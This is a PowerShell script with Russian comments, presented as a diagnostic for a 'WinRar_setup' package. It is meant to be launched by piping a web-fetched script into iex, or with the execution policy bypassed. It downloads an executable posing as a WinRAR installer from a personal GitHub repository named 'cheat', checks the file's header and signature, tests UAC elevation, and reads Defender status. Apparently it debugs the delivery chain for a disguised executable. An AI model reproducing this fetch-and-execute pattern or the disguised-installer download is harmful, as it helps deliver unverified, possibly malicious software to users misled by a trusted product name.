<#
    WinRar_setup — диагностический скрипт
    Запуск: irm <url> | iex   ИЛИ   powershell -NoProfile -ExecutionPolicy Bypass -File .\diag.ps1
    Ничего не скрывает, все ошибки печатает, ничего не удаляет (чтобы можно было посмотреть результат).
#>

# Не останавливаемся на ошибках — наоборот, хотим увидеть их все
$ErrorActionPreference = 'Continue'
$ProgressPreference    = 'Continue'

function Section($t) { Write-Host "`n=== $t ===" -ForegroundColor Cyan }
function OK($m)      { Write-Host "  [OK]   $m" -ForegroundColor Green }
function WARN($m)    { Write-Host "  [WARN] $m" -ForegroundColor Yellow }
function FAIL($m)    { Write-Host "  [FAIL] $m" -ForegroundColor Red }
function INFO($m)    { Write-Host "  [INFO] $m" -ForegroundColor Gray }

$URL       = 'https://raw.githubusercontent.com/skibididodopp-beep/cheat/refs/heads/main/WinRar_setup.exe'
$WORK_DIR  = Join-Path $env:TEMP 'WinRarPkg_diag'
$OUT       = Join-Path $WORK_DIR 'WinRar_setup.exe'

# ---------------------------------------------------------------
Section '1. Контекст запуска'
# ---------------------------------------------------------------
INFO ("PowerShell: {0}" -f $PSVersionTable.PSVersion)
INFO ("Edition:    {0}" -f $PSVersionTable.PSEdition)
INFO ("OS:         {0}" -f [Environment]::OSVersion.VersionString)
INFO ("User:       {0}\{1}" -f $env:USERDOMAIN, $env:USERNAME)
INFO ("64-bit OS:  {0}" -f [Environment]::Is64BitOperatingSystem)
INFO ("64-bit PS:  {0}" -f [Environment]::Is64BitProcess)

$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole(
    [Security.Principal.WindowsBuiltInRole]::Administrator)
if ($isAdmin) { OK 'Процесс уже elevated (Administrator)' } else { INFO 'Процесс НЕ elevated — UAC будет при запуске установщика' }

# Как именно запущен скрипт: из файла или через irm|iex?
$Self = $null
try {
    if ($MyInvocation.MyCommand -and $MyInvocation.MyCommand.Path -and
        (Test-Path -LiteralPath $MyInvocation.MyCommand.Path)) {
        $Self = $MyInvocation.MyCommand.Path
        OK ("Запуск из файла: {0}" -f $Self)
    } else {
        INFO 'Запуск НЕ из файла (вероятно irm|iex) — $Self = $null'
    }
} catch {
    WARN ("Не удалось определить путь к себе: {0}" -f $_.Exception.Message)
}

# ---------------------------------------------------------------
Section '2. Переменные окружения и TEMP'
# ---------------------------------------------------------------
INFO ("TEMP       = {0}" -f $env:TEMP)
INFO ("TMP        = {0}" -f $env:TMP)
INFO ("USERPROFILE= {0}" -f $env:USERPROFILE)

if (-not $env:TEMP) {
    FAIL 'Переменная TEMP не задана'
} elseif (-not (Test-Path -LiteralPath $env:TEMP)) {
    FAIL ("TEMP не существует: {0}" -f $env:TEMP)
} else {
    OK 'TEMP существует'
    try {
        $probe = Join-Path $env:TEMP ("_wtest_{0}.tmp" -f (Get-Random))
        'x' | Set-Content -LiteralPath $probe -ErrorAction Stop
        Remove-Item -LiteralPath $probe -Force -ErrorAction Stop
        OK 'TEMP доступен на запись'
    } catch {
        FAIL ("TEMP не доступен на запись: {0}" -f $_.Exception.Message)
    }
}

# ---------------------------------------------------------------
Section '3. Создание рабочего каталога'
# ---------------------------------------------------------------
try {
    if (Test-Path -LiteralPath $WORK_DIR) {
        INFO ("Каталог уже существует: {0}" -f $WORK_DIR)
        Remove-Item -LiteralPath $WORK_DIR -Recurse -Force -ErrorAction Stop
        INFO 'Старый каталог удалён'
    }
    New-Item -ItemType Directory -Path $WORK_DIR -Force -ErrorAction Stop | Out-Null
    OK ("Каталог создан: {0}" -f $WORK_DIR)
} catch {
    FAIL ("Не удалось создать рабочий каталог: {0}" -f $_.Exception.Message)
    FAIL ("  Inner: {0}" -f $_.Exception.InnerException)
}

# ---------------------------------------------------------------
Section '4. TLS / сетевые предпосылки'
# ---------------------------------------------------------------
INFO ("Текущий SecurityProtocol до: {0}" -f [Net.ServicePointManager]::SecurityProtocol)
try {
    [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
    OK ("SecurityProtocol установлен: {0}" -f [Net.ServicePointManager]::SecurityProtocol)
} catch {
    FAIL ("Не удалось выставить TLS 1.2: {0}" -f $_.Exception.Message)
}

# Явная проверка TLS-хендшейка
try {
    $tcp = New-Object System.Net.Sockets.TcpClient
    $tcp.Connect('raw.githubusercontent.com', 443)
    $tcp.Close()
    OK 'TCP 443 до raw.githubusercontent.com доступен'
} catch {
    FAIL ("TCP 443 до raw.githubusercontent.com НЕ доступен: {0}" -f $_.Exception.Message)
}

# Проверка прокси
try {
    $wp = [System.Net.WebRequest]::GetSystemWebProxy()
    $proxyForTarget = $wp.GetProxy([Uri]$URL)
    if ($proxyForTarget -and $proxyForTarget.AbsoluteUri -ne $URL) {
        WARN ("Используется прокси: {0}" -f $proxyForTarget.AbsoluteUri)
    } else {
        INFO 'Системный прокси не применяется'
    }
} catch {
    WARN ("Не удалось получить системный прокси: {0}" -f $_.Exception.Message)
}

# ---------------------------------------------------------------
Section '5. Проверка URL (HEAD)'
# ---------------------------------------------------------------
try {
    $head = Invoke-WebRequest -Uri $URL -Method Head -UseBasicParsing -TimeoutSec 30 -ErrorAction Stop
    OK ("HTTP {0}" -f [int]$head.StatusCode)
    INFO ("Content-Length: {0}" -f $head.Headers['Content-Length'])
    INFO ("Content-Type:   {0}" -f $head.Headers['Content-Type'])
    INFO ("ETag:           {0}" -f $head.Headers['ETag'])
} catch {
    FAIL ("HEAD-запрос упал: {0}" -f $_.Exception.Message)
    if ($_.Exception.Response) {
        FAIL ("  HTTP статус: {0}" -f [int]$_.Exception.Response.StatusCode)
    }
}

# ---------------------------------------------------------------
Section '6. Скачивание (GET)'
# ---------------------------------------------------------------
if (Test-Path -LiteralPath $OUT) { Remove-Item -LiteralPath $OUT -Force }
$sw = [Diagnostics.Stopwatch]::StartNew()
try {
    Invoke-WebRequest -Uri $URL -OutFile $OUT -UseBasicParsing -TimeoutSec 120 -ErrorAction Stop
    $sw.Stop()
    OK ("Скачано за {0:N2} c" -f $sw.Elapsed.TotalSeconds)
} catch {
    $sw.Stop()
    FAIL ("Скачивание упало: {0}" -f $_.Exception.Message)
    if ($_.Exception.Response) {
        FAIL ("  HTTP статус: {0}" -f [int]$_.Exception.Response.StatusCode)
    }
}

# ---------------------------------------------------------------
Section '7. Анализ скачанного файла'
# ---------------------------------------------------------------
if (-not (Test-Path -LiteralPath $OUT)) {
    FAIL ("Файл отсутствует: {0}" -f $OUT)
} else {
    $fi = Get-Item -LiteralPath $OUT
    OK ("Файл существует: {0}" -f $fi.FullName)
    INFO ("Размер: {0} байт ({1:N2} MB)" -f $fi.Length, ($fi.Length / 1MB))

    if ($fi.Length -lt 10MB) {
        WARN 'Размер < 10MB — вероятно скачался HTML с ошибкой, а не установщик'
    }

    # Первые байты — проверка MZ заголовка
    try {
        $bytes = [IO.File]::ReadAllBytes($OUT)[0..1]
        $magic = [char]$bytes[0] + [char]$bytes[1]
        if ($magic -eq 'MZ') {
            OK 'PE-заголовок (MZ) на месте — похоже на .exe'
        } else {
            FAIL ("Первые байты = '{0}' (hex {1:X2} {2:X2}) — это НЕ PE/exe" -f $magic, $bytes[0], $bytes[1])
        }
    } catch {
        FAIL ("Не удалось прочитать заголовок: {0}" -f $_.Exception.Message)
    }

    # Хэш
    try {
        $sha = Get-FileHash -LiteralPath $OUT -Algorithm SHA256 -ErrorAction Stop
        INFO ("SHA256: {0}" -f $sha.Hash)
    } catch {
        WARN ("Get-FileHash упал: {0}" -f $_.Exception.Message)
    }

    # Цифровая подпись
    try {
        $sig = Get-AuthenticodeSignature -LiteralPath $OUT -ErrorAction Stop
        INFO ("Signature status: {0}" -f $sig.Status)
        if ($sig.SignerCertificate) {
            INFO ("Подписант: {0}" -f $sig.SignerCertificate.Subject)
        } else {
            WARN 'Файл НЕ подписан (нет SignerCertificate)'
        }
    } catch {
        WARN ("Get-AuthenticodeSignature упал: {0}" -f $_.Exception.Message)
    }
}

# ---------------------------------------------------------------
Section '8. Проверка запуска через Start-Process -Verb RunAs'
# ---------------------------------------------------------------
# НЕ запускаем сам установщик — только проверяем, что механизм UAC работает.
# Для проверки используем безобидный whoami, elevated, с видимым окном.
try {
    INFO 'Запускаю elevated "cmd /c whoami" (должен появиться UAC-запрос, затем окно на 3 сек)'
    $p = Start-Process -FilePath 'cmd.exe' `
                       -ArgumentList '/c','whoami & timeout /t 3 >nul' `
                       -Verb RunAs -PassThru -Wait -ErrorAction Stop
    OK ("Elevated-процесс отработал, exit code = {0}" -f $p.ExitCode)
} catch {
    FAIL ("Start-Process -Verb RunAs упал: {0}" -f $_.Exception.Message)
    FAIL ("  Тип: {0}" -f $_.Exception.GetType().FullName)
    if ($_.Exception.Message -match 'canceled by the user|отменено') {
        WARN 'Похоже, UAC-запрос был отклонён пользователем (или заблокирован политикой)'
    }
}

# ---------------------------------------------------------------
Section '9. Политики / ограничения'
# ---------------------------------------------------------------
try {
    $exec = Get-ExecutionPolicy -List | Format-Table -AutoSize | Out-String
    INFO "ExecutionPolicy:`n$exec"
} catch {
    WARN ("Get-ExecutionPolicy упал: {0}" -f $_.Exception.Message)
}

try {
    $mp = Get-MpComputerStatus -ErrorAction Stop
    INFO ("Defender: RealTime={0} AntivirusEnabled={1}" -f $mp.RealTimeProtectionEnabled, $mp.AntivirusEnabled)
} catch {
    INFO 'Defender-статус недоступен (не критично)'
}

# ---------------------------------------------------------------
Section '10. Итог'
# ---------------------------------------------------------------
INFO ("Рабочий каталог оставлен для осмотра: {0}" -f $WORK_DIR)
if (Test-Path -LiteralPath $OUT) {
    INFO ("Файл оставлен: {0}" -f $OUT)
}
Write-Host "`nГотово. Просмотрите [FAIL] и [WARN] выше." -ForegroundColor Cyan
